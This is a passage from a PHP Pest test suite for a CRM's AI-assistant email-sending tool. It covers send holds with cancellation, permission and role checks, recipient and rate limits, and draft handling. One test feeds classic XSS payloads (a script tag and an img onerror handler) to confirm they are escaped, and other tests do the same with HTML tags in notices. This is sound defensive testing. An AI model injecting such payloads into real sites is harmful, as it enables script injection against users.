    expect($sent->privacy_tier)->toBe(EmailPrivacyTier::PRIVATE)
        ->and($sent->privacy_tier_customized)->toBeFalse();
});

it('expands the default signature into the sent body', function (): void {
    EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'content_html' => '<p>Dana, Acme</p>',
    ]);

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)
        ->toContain('<p>Dana, Acme</p>')
        ->not->toContain('data-type="customBlock"');
});

it('leaves the signature out of a sent body when asked to', function (mixed $flag): void {
    EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'content_html' => '<p>Dana, Acme</p>',
    ]);

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['include_signature' => $flag]));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)->not->toContain('Dana, Acme');
})->with([
    'false' => false,
    'zero' => 0,
    'zero string' => '0',
]);

it('escapes raw html in a sent body', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, [
        'body' => 'Hi <script>alert(1)</script> <img src=x onerror=alert(1)> **safe**',
    ]));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)
        ->not->toContain('<script')
        ->not->toContain('<img')
        ->toContain('<strong>safe</strong>');
});

it('keeps merge tags literal in a sent body', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, [
        'body' => 'Dated {today} and {{ today }} and {first_name}',
    ]));

    $html = Email::query()->with('body')->findOrFail($data['id'])->body->body_html;

    expect(html_entity_decode(strip_tags($html)))->toBe('Dated {today} and {{ today }} and {first_name}')
        ->and($html)->not->toContain(now()->toFormattedDateString());
});

it('fills a merge tag in the mailbox signature while the body keeps its own literal', function (): void {
    EmailSignature::factory()->default()->create([
        'connected_account_id' => $this->viewerAccount->id,
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
        'content_html' => '<p>Dana, {today}</p>',
    ]);

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['body' => 'Dated {today}']));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)
        ->toContain('Dated {today}')
        ->toContain('<p>Dana, '.now()->toFormattedDateString().'</p>');
});

it('keeps a link whose address holds braces working in a sent body', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, [
        'body' => 'Read [the docs](https://acme.test/a/{id}) now',
    ]));

    expect(Email::query()->with('body')->findOrFail($data['id'])->body->body_html)
        ->toContain('<a href="https://acme.test/a/%7Bid%7D">the docs</a>')
        ->not->toContain(now()->toFormattedDateString());
});

it('tells the user an email is held, with a way to cancel it', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    $notice = EmailSendHeldNotification::present($this->viewer->notifications()->sole());

    expect($notice->getBody())->toContain('Next steps')->toContain('client@acme.test')->toContain('5 minutes')
        ->and(collect($notice->getActions())->map(fn (Action $action): string => $action->getName())->all())->toContain('cancelSend')
        ->and(collect($notice->getActions())->map(fn (Action $action): array => $action->getEventData())->all())->toBe([['emailId' => $data['id']]]);
});

it('stores the held notice at once, without waiting for the queue', function (): void {
    Queue::fake();

    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect($this->viewer->notifications()->count())->toBe(1);
});

it('names the connection in the notice from the token name', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], 'Desk Agent', sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getTitle())->toBe('Desk Agent queued an email');
});

it('names the connection in the notice from the oauth client', function (): void {
    $client = Client::query()->forceCreate([
        'id' => (string) Str::uuid(),
        'name' => 'Claude Desktop',
        'redirect_uris' => ['https://example.com/callback'],
        'grant_types' => ['authorization_code'],
        'revoked' => false,
        'owner_type' => $this->viewer->getMorphClass(),
        'owner_id' => $this->viewer->getKey(),
    ]);

    Passport::actingAs($this->viewer, ['mcp:use', 'email:send'], client: $client);

    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getTitle())->toBe('Claude Desktop queued an email');
});

it('falls back to a generic name when the connection has none', function (): void {
    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getTitle())->toBe('An AI assistant queued an email');
});

it('cancels a held email from the notification', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    $this->actingAs($this->viewer);
    Filament::setTenant($this->workspace);

    livewire(EmailAccessNotificationHandler::class)
        ->dispatch('cancel-held-send', emailId: $data['id']);

    expect(Email::query()->findOrFail($data['id'])->status)->toBe(EmailStatus::CANCELLED);
});

it('threads a reply onto an email the caller may view', function (): void {
    $original = ($this->emailFrom)($this->viewer, ['rfc_message_id' => '<orig@acme.test>']);

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['in_reply_to_email_id' => $original->id]));

    expect(Email::query()->findOrFail($data['id'])->in_reply_to)->toBe('<orig@acme.test>');
});

it('refuses a reply aimed at an email the caller may not view', function (): void {
    $private = ($this->emailFrom)($this->coworker, ['privacy_tier' => EmailPrivacyTier::PRIVATE]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['in_reply_to_email_id' => $private->id]))
        ->assertHasErrors(["Email with ID [{$private->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('answers a missing reply target the same way as a hidden one', function (): void {
    $missing = (string) Str::ulid();

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['in_reply_to_email_id' => $missing]))
        ->assertHasErrors(["Email with ID [{$missing}] not found."]);
});

it('refuses to send from a mailbox the caller does not own or that cannot send', function (): void {
    $receiveOnly = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->withoutSend()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->viewer->id,
    ]));

    foreach ([$this->coworkerAccount, $receiveOnly] as $account) {
        RelaticleServer::actingAs($this->viewer)
            ->tool(SendEmailTool::class, sendArguments($account))
            ->assertHasErrors(['Pick one of your own mailboxes that can send. List your mailboxes to find one.']);
    }

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('refuses to send from the caller own mailbox in another workspace', function (): void {
    $elsewhere = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->create([
        'workspace_id' => Workspace::factory()->create()->id,
        'user_id' => $this->viewer->id,
    ]));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($elsewhere))
        ->assertHasErrors(['Pick one of your own mailboxes that can send. List your mailboxes to find one.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('refuses to send from a mailbox that needs reconnecting', function (EmailAccountStatus $status): void {
    $this->viewerAccount->update(['status' => $status]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors(['Pick one of your own mailboxes that can send. List your mailboxes to find one.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
})->with([
    'reauth required' => EmailAccountStatus::REAUTH_REQUIRED,
    'error' => EmailAccountStatus::ERROR,
]);

it('refuses a reply aimed at the caller own unsent mail', function (EmailStatus $status): void {
    $draft = ($this->emailFrom)($this->viewer, ['status' => $status, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['in_reply_to_email_id' => $draft->id]))
        ->assertHasErrors(["Email with ID [{$draft->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->whereKeyNot($draft->id)->count())->toBe(0);
})->with([
    'draft' => EmailStatus::DRAFT,
    'queued' => EmailStatus::QUEUED,
]);

it('follows the workspace an unpinned token names in a header for the send role', function (): void {
    $other = Workspace::factory()->create();
    $other->users()->attach($this->viewer, ['role' => WorkspaceRole::Viewer->value]);

    expect(listedToolNamesIn($this->viewer, ['read', 'email:send'], $this->workspace))->toContain('send-email-tool')
        ->and(listedToolNamesIn($this->viewer, ['read', 'email:send'], $other))->not->toContain('send-email-tool');
});

it('requires a recipient, a subject and a body', function (array $missing): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, array_diff_key(sendArguments($this->viewerAccount), array_flip($missing)))
        ->assertHasErrors();

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
})->with([
    'no recipient' => [['to']],
    'no subject' => [['subject']],
    'no body' => [['body']],
]);

it('rejects empty and wrongly typed arguments', function (array $overrides): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, $overrides))
        ->assertHasErrors();

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
})->with([
    'empty subject' => [['subject' => '']],
    'blank body' => [['body' => '   ']],
    'empty recipient list' => [['to' => []]],
    'recipient as a string' => [['to' => 'client@acme.test']],
    'invalid recipient' => [['to' => ['not-an-address']]],
    'too many recipients' => [['to' => array_map(fn (int $number): string => "person{$number}@acme.test", range(1, 21))]],
    'subject as a list' => [['subject' => ['Next steps']]],
    'invalid cc' => [['cc' => ['nope']]],
    'blank recipient' => [['to' => [' ']]],
    'signature flag as text' => [['include_signature' => 'maybe']],
    'body over the limit' => [['body' => str_repeat('a', 50001)]],
]);

it('refuses an address over 255 characters in a send', function (): void {
    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['to' => [str_repeat('a', 250).'@acme.test']]))
        ->assertHasErrors(['The to.0 field must not be greater than 255 characters.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('reports the outbox cap instead of queuing past it', function (): void {
    config(['email-integration.outbox.max_queued_per_user' => 0]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors(['You have 0 emails queued. Clear the outbox before queuing more.']);
});

it('does not turn an unrelated runtime failure into a message for the client', function (): void {
    config(['app.debug' => false]);
    Email::creating(fn (): never => throw new ModelNotFoundException('internal detail'));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors(['An internal server error occurred.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('keeps the send tool from a viewer who holds the send grant', function (): void {
    $viewer = memberWithRole($this->workspace, WorkspaceRole::Viewer);
    $mailbox = mailboxOf($viewer, $this->workspace);

    expect(listedToolNames($viewer, ['read', 'email:send']))->not->toContain('send-email-tool', 'send-email-draft-tool', 'cancel-email-tool', 'reschedule-email-tool', 'retry-email-tool');

    RelaticleServer::actingAs($viewer)
        ->tool(SendEmailTool::class, sendArguments($mailbox))
        ->assertHasErrors(['Tool [send-email-tool] not found.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('refuses the action itself to a user whose role may not send', function (): void {
    $viewer = memberWithRole($this->workspace, WorkspaceRole::Viewer);
    $mailbox = mailboxOf($viewer, $this->workspace);

    expect(fn () => resolve(QueueAgentEmailAction::class)->execute($viewer, [
        'connected_account_id' => (string) $mailbox->getKey(),
        'to' => ['client@acme.test'],
        'subject' => 'Next steps',
        'body' => 'Hello',
    ], EmailCreationSource::MCP, new AgentConnection('Desk Agent')))->toThrow(HttpException::class);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('refuses the action itself to a user with no current workspace', function (): void {
    $user = User::factory()->create();

    expect(fn () => resolve(QueueAgentEmailAction::class)->execute($user, [
        'connected_account_id' => (string) $this->viewerAccount->getKey(),
        'to' => ['client@acme.test'],
        'subject' => 'Next steps',
        'body' => 'Hello',
    ], EmailCreationSource::MCP, new AgentConnection('Desk Agent')))->toThrow(HttpException::class);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('takes the send tool away when a member is demoted to viewer', function (): void {
    $member = memberWithRole($this->workspace, WorkspaceRole::Member);

    expect(listedToolNames($member, ['read', 'email:send']))->toContain('send-email-tool');

    $this->workspace->users()->updateExistingPivot($member->id, ['role' => WorkspaceRole::Viewer->value]);

    expect(listedToolNames($member->fresh(), ['read', 'email:send']))->not->toContain('send-email-tool');
});

it('lists the send tool only for a token that holds the send grant', function (): void {
    expect(listedToolNames($this->viewer, ['read', 'email:read', 'email:draft']))->not->toContain('send-email-tool', 'send-email-draft-tool', 'cancel-email-tool', 'reschedule-email-tool', 'retry-email-tool')
        ->and(listedToolNames($this->viewer, ['read', 'email:send']))->toContain('send-email-tool', 'send-email-draft-tool', 'cancel-email-tool', 'reschedule-email-tool', 'retry-email-tool', 'list-email-accounts-tool');
});

it('lists no email tool while the email feature is off', function (): void {
    Feature::define(EmailIntegration::class, false);

    expect(array_values(array_filter(
        listedToolNames($this->viewer, ['read', 'email:read', 'email:draft', 'email:send']),
        fn (string $name): bool => str_contains($name, 'email'),
    )))->toBe([]);
});

it('cancels a held email from another workspace of the same user', function (): void {
    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    $elsewhere = Workspace::factory()->create();
    $elsewhere->users()->attach($this->viewer, ['role' => WorkspaceRole::Member->value]);
    $this->viewer->switchWorkspace($elsewhere);

    $this->actingAs($this->viewer->fresh());
    Filament::setTenant($elsewhere);

    livewire(EmailAccessNotificationHandler::class)
        ->dispatch('cancel-held-send', emailId: $data['id']);

    expect(Email::query()->findOrFail($data['id'])->status)->toBe(EmailStatus::CANCELLED);
});

it('escapes the subject and the connection name in the notice', function (): void {
    sendOverHttp($this->viewer, ['read', 'email:send'], '<b>Bot</b>', sendArguments($this->viewerAccount, [
        'subject' => 'Lunch<span style="display:none">',
    ]));

    $notice = EmailSendHeldNotification::present($this->viewer->notifications()->sole());

    expect($notice->getTitle())->toContain('&lt;b&gt;')->not->toContain('<b>')
        ->and($notice->getBody())->toContain('&lt;span')->not->toContain('<span');
});

it('escapes every recipient in the notice', function (): void {
    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['to' => ['"<i>x</i>"@acme.test']]));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain('&lt;i&gt;')->not->toContain('<i>');
});

it('names every recipient in the notice', function (): void {
    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, [
        'to' => ['self@acme.test'],
        'cc' => ['boss@acme.test'],
        'bcc' => ['outsider@other.test'],
    ]));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())
        ->toContain('self@acme.test')
        ->toContain('boss@acme.test')
        ->toContain('outsider@other.test');
});

it('names the workspace in the notice', function (): void {
    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain(e($this->workspace->name));
});

it('says one minute for a hold of sixty seconds', function (): void {
    config(['email-integration.outbox.agent_send_hold_seconds' => 60]);

    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain('in 1 minute.');
});

it('says five minutes for the default hold', function (): void {
    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain('in 5 minutes.');
});

it('rounds the minutes in the notice down', function (): void {
    config(['email-integration.outbox.agent_send_hold_seconds' => 150]);

    emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain('in 2 minutes.');
});

it('holds for at least a minute whatever the config says', function (int $configured): void {
    config(['email-integration.outbox.agent_send_hold_seconds' => $configured]);
    $this->travelTo(now()->startOfSecond());

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect(Email::query()->findOrFail($data['id'])->scheduled_for->equalTo(now()->addSeconds(60)))->toBeTrue()
        ->and(EmailSendHeldNotification::present($this->viewer->notifications()->sole())->getBody())->toContain('in 1 minute.');
})->with([
    'zero' => 0,
    'negative' => -5,
]);

it('leaves no email behind when the notice cannot be stored', function (): void {
    config(['app.debug' => false]);
    Notification::creating(fn (): never => throw new RuntimeException('notifications down'));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors(['An internal server error occurred.']);

    expect(Email::query()->count())->toBe(0)
        ->and(EmailBody::query()->count())->toBe(0)
        ->and(EmailParticipant::query()->count())->toBe(0)
        ->and(Notification::query()->count())->toBe(0);
});

it('stops an assistant from holding more than ten emails at once', function (): void {
    $this->travelTo(now()->startOfSecond());

    agentEmailsDueAt($this, now()->addMinutes(5));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors([agentLimitMessage(now()->addMinutes(5))]);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(10);
});

it('names the present moment when the ten held emails are already overdue', function (): void {
    $this->travelTo(now()->startOfSecond());
    agentEmailsDueAt($this, now()->subMinutes(10));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount))
        ->assertHasErrors([agentLimitMessage(now())]);
});

it('lets an assistant send while its earlier emails are due more than a day out', function (): void {
    agentEmailsDueAt($this, now()->addDays(5));

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect($data['status'])->toBe('queued')
        ->and(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(11);
});

it('accepts a send scheduled past the next day while ten are due within it', function (): void {
    agentEmailsDueAt($this, now()->addMinutes(5));

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => now()->addDays(2)->toIso8601String()]));

    expect($data['status'])->toBe('queued');
});

it('refuses to move an assistant email into a day that already holds ten', function (): void {
    $this->travelTo(now()->startOfSecond());
    agentEmailsDueAt($this, now()->addMinutes(5));
    $later = ($this->emailFrom)($this->viewer, ['status' => EmailStatus::QUEUED, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'creation_source' => EmailCreationSource::MCP, 'scheduled_for' => now()->addDays(3)]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(RescheduleEmailTool::class, ['id' => $later->id, 'scheduled_for' => now()->addHour()->toIso8601String()])
        ->assertHasErrors([agentLimitMessage(now()->addMinutes(5), "Not moved. It still leaves at {$later->scheduled_for->utc()->format('H:i')} UTC ({$later->scheduled_for->utc()->toIso8601ZuluString()}).")]);

    expect($later->fresh()->scheduled_for->equalTo(now()->addDays(3)))->toBeTrue();
});

it('lets an assistant move one of the ten emails already due within the day', function (): void {
    agentEmailsDueAt($this, now()->addMinutes(5));
    $due = Email::query()->where('status', EmailStatus::QUEUED)->firstOrFail();

    $data = emailToolData($this->viewer, RescheduleEmailTool::class, ['id' => $due->id, 'scheduled_for' => now()->addHour()->toIso8601String()]);

    expect($data['status'])->toBe('queued')
        ->and($due->fresh()->scheduled_for->isAfter(now()->addMinutes(30)))->toBeTrue();
});

it('still caps how many assistant emails a user can queue for later', function (): void {
    config(['email-integration.outbox.max_queued_per_user' => 10]);
    agentEmailsDueAt($this, now()->addDays(5));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => now()->addDays(5)->toIso8601String()]))
        ->assertHasErrors(['You have 10 emails queued. Clear the outbox before queuing more.']);
});

it('does not count the user own queued mail toward the assistant cap', function (): void {
    foreach (range(1, 10) as $number) {
        Email::factory()->outbound()->create([
            'workspace_id' => $this->workspace->id,
            'user_id' => $this->viewer->id,
            'connected_account_id' => $this->viewerAccount->getKey(),
            'status' => EmailStatus::QUEUED,
            'creation_source' => EmailCreationSource::COMPOSE,
            'scheduled_for' => now()->addMinutes(5),
        ]);
    }

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect($data['status'])->toBe('queued');
});

it('does not count email sent through rela toward the ten held assistant emails', function (): void {
    foreach (range(1, 10) as $number) {
        Email::factory()->outbound()->create([
            'workspace_id' => $this->workspace->id,
            'user_id' => $this->viewer->id,
            'connected_account_id' => $this->viewerAccount->getKey(),
            'status' => EmailStatus::QUEUED,
            'creation_source' => EmailCreationSource::CHAT,
            'scheduled_for' => now()->addSeconds(5),
        ]);
    }

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount));

    expect($data['status'])->toBe('queued');
});

it('refuses more than twenty recipients across to, cc and bcc', function (): void {
    $addresses = fn (string $prefix, int $count): array => array_map(fn (int $number): string => "{$prefix}{$number}@acme.test", range(1, $count));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, [
            'to' => $addresses('to', 10),
            'cc' => $addresses('cc', 6),
            'bcc' => $addresses('bcc', 5),
        ]))
        ->assertHasErrors(['An email can go to at most 20 recipients in total across to, cc and bcc.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
});

it('names the total limit when one list alone holds more than twenty recipients', function (string $field): void {
    $addresses = array_map(fn (int $number): string => "person{$number}@acme.test", range(1, 21));

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, [$field => $addresses]))
        ->assertHasErrors(['An email can go to at most 20 recipients in total across to, cc and bcc.']);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
})->with(['to', 'cc', 'bcc']);

it('accepts twenty recipients across to, cc and bcc', function (): void {
    $addresses = fn (string $prefix, int $count): array => array_map(fn (int $number): string => "{$prefix}{$number}@acme.test", range(1, $count));

    $data = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, [
        'to' => $addresses('to', 10),
        'cc' => $addresses('cc', 5),
        'bcc' => $addresses('bcc', 5),
    ]));

    expect($data['status'])->toBe('queued');
});

it('gives a wildcard token no email tool', function (): void {
    expect(array_values(array_filter(
        listedToolNames($this->viewer, ['*']),
        fn (string $name): bool => str_contains($name, 'email'),
    )))->toBe([]);
});

it('sends a stored draft as the user left it, holds it, and leaves no draft behind', function (): void {
    $this->travelTo(now()->startOfSecond());

    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['cc' => ['boss@acme.test']]))['id'];
    EmailBody::query()->where('email_id', $draftId)->update(['body_html' => '<p>Edited by Dana in Relaticle</p>']);

    $data = emailToolData($this->viewer, SendEmailDraftTool::class, ['draft_id' => $draftId]);

    $email = Email::query()->with(['body', 'participants'])->findOrFail($data['id']);

    expect($data['status'])->toBe('queued')
        ->and($data['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String())
        ->and($email->creation_source)->toBe(EmailCreationSource::MCP)
        ->and($email->body->body_html)->toContain('Edited by Dana in Relaticle')
        ->and($email->participants->where('role', EmailParticipantRole::CC)->pluck('email_address')->all())->toBe(['boss@acme.test'])
        ->and(Email::query()->whereKey($draftId)->withTrashed()->exists())->toBeFalse()
        ->and($this->viewer->notifications()->count())->toBe(1);

    expect(array_column(listedEmails($this->viewer, ['status' => 'queued']), 'id'))->toBe([$email->id])
        ->and(listedEmails($this->viewer, ['status' => 'draft']))->toBe([]);

    $email->update(['status' => EmailStatus::SENT, 'sent_at' => now()]);

    expect(listedEmails($this->viewer, ['status' => 'sent'])[0]['id'])->toBe($email->id);
});

it('sends a draft once, however often it is asked to', function (): void {
    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount))['id'];

    emailToolData($this->viewer, SendEmailDraftTool::class, ['draft_id' => $draftId]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailDraftTool::class, ['draft_id' => $draftId])
        ->assertHasErrors(["Draft with ID [{$draftId}] not found."]);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(1);
});

it('refuses to send a teammate draft', function (): void {
    $draft = ($this->emailFrom)($this->coworker, ['status' => EmailStatus::DRAFT, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailDraftTool::class, ['draft_id' => $draft->id])
        ->assertHasErrors(["Draft with ID [{$draft->id}] not found."]);

    expect(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0)
        ->and($draft->fresh()->status)->toBe(EmailStatus::DRAFT);
});

it('keeps a draft that cannot be sent yet and says why', function (array $overrides, string $error): void {
    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, $overrides))['id'];

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailDraftTool::class, ['draft_id' => $draftId])
        ->assertHasErrors([$error]);

    expect(Email::query()->whereKey($draftId)->value('status'))->toBe(EmailStatus::DRAFT)
        ->and(Email::query()->where('status', EmailStatus::QUEUED)->count())->toBe(0);
})->with([
    'no recipient' => [['to' => []], 'This draft has no recipient. Update it with at least one address in to.'],
    'no subject' => [['subject' => null], 'This draft has no subject. Update it with one.'],
]);

it('threads a sent reply draft and quotes the original below it', function (): void {
    $original = ($this->emailFrom)($this->viewer);
    EmailBody::query()->create(['email_id' => $original->id, 'body_html' => '<p>Original question</p>', 'body_text' => 'Original question']);

    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['in_reply_to_email_id' => $original->id]))['id'];

    $email = Email::query()->with('body')->findOrFail(emailToolData($this->viewer, SendEmailDraftTool::class, ['draft_id' => $draftId])['id']);

    expect($email->in_reply_to)->toBe($original->rfc_message_id)
        ->and($email->body->body_html)->toContain('<blockquote')
        ->toContain('Original question');
});

it('quotes the caller own copy when a teammate holds a restricted copy of the original', function (): void {
    $original = ($this->emailFrom)($this->viewer, ['rfc_message_id' => '<quoted@acme.test>']);
    EmailBody::query()->create(['email_id' => $original->id, 'body_html' => '<p>Original question</p>', 'body_text' => 'Original question']);

    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount, ['in_reply_to_email_id' => $original->id]))['id'];

    ($this->emailFrom)($this->coworker, ['rfc_message_id' => '<quoted@acme.test>', 'privacy_tier' => EmailPrivacyTier::METADATA_ONLY]);
    $original->touch();

    $email = Email::query()->with('body')->findOrFail(emailToolData($this->viewer, SendEmailDraftTool::class, ['draft_id' => $draftId])['id']);

    expect($email->body->body_html)->toContain('Original question');
});

it('sends at the chosen time, never sooner than the hold', function (): void {
    $this->travelTo(now()->startOfSecond());

    $later = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => now()->addDay()->toIso8601String()]));
    $sooner = emailToolData($this->viewer, SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => now()->addSeconds(30)->toIso8601String()]));

    expect($later['scheduled_for'])->toBe(now()->addDay()->toIso8601String())
        ->and($sooner['scheduled_for'])->toBe(now()->addSeconds(300)->toIso8601String());

    RelaticleServer::actingAs($this->viewer)
        ->tool(SendEmailTool::class, sendArguments($this->viewerAccount, ['scheduled_for' => now()->subHour()->toIso8601String()]))
        ->assertHasErrors();
});

it('rewrites the caller own draft and keeps a teammate draft out of reach', function (): void {
    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount))['id'];

    emailToolData($this->viewer, UpdateEmailDraftTool::class, draftArguments($this->viewerAccount, [
        'draft_id' => $draftId,
        'to' => ['new@acme.test'],
        'subject' => 'Revised terms',
    ]));

    $draft = Email::query()->with('participants')->findOrFail($draftId);

    expect($draft->subject)->toBe('Revised terms')
        ->and($draft->status)->toBe(EmailStatus::DRAFT)
        ->and($draft->participants->pluck('email_address')->all())->toBe(['new@acme.test']);

    $teammates = ($this->emailFrom)($this->coworker, ['status' => EmailStatus::DRAFT, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null, 'subject' => 'Theirs']);

    RelaticleServer::actingAs($this->viewer)
        ->tool(UpdateEmailDraftTool::class, draftArguments($this->viewerAccount, ['draft_id' => $teammates->id]))
        ->assertHasErrors(["Draft with ID [{$teammates->id}] not found."]);

    expect($teammates->fresh()->subject)->toBe('Theirs');
});

it('deletes the caller own draft and keeps a teammate draft out of reach', function (): void {
    $draftId = emailToolData($this->viewer, CreateEmailDraftTool::class, draftArguments($this->viewerAccount))['id'];

    expect(emailToolData($this->viewer, DeleteEmailDraftTool::class, ['draft_id' => $draftId]))->toBe(['deleted' => true, 'id' => $draftId])
        ->and(Email::query()->whereKey($draftId)->withTrashed()->exists())->toBeFalse();

    $teammates = ($this->emailFrom)($this->coworker, ['status' => EmailStatus::DRAFT, 'direction' => EmailDirection::OUTBOUND, 'sent_at' => null]);

    RelaticleServer::actingAs($this->viewer)
        ->tool(DeleteEmailDraftTool::class, ['draft_id' => $teammates->id])
        ->assertHasErrors(["Draft with ID [{$teammates->id}] not found."]);

    expect($teammates->fresh())->not->toBeNull();
});

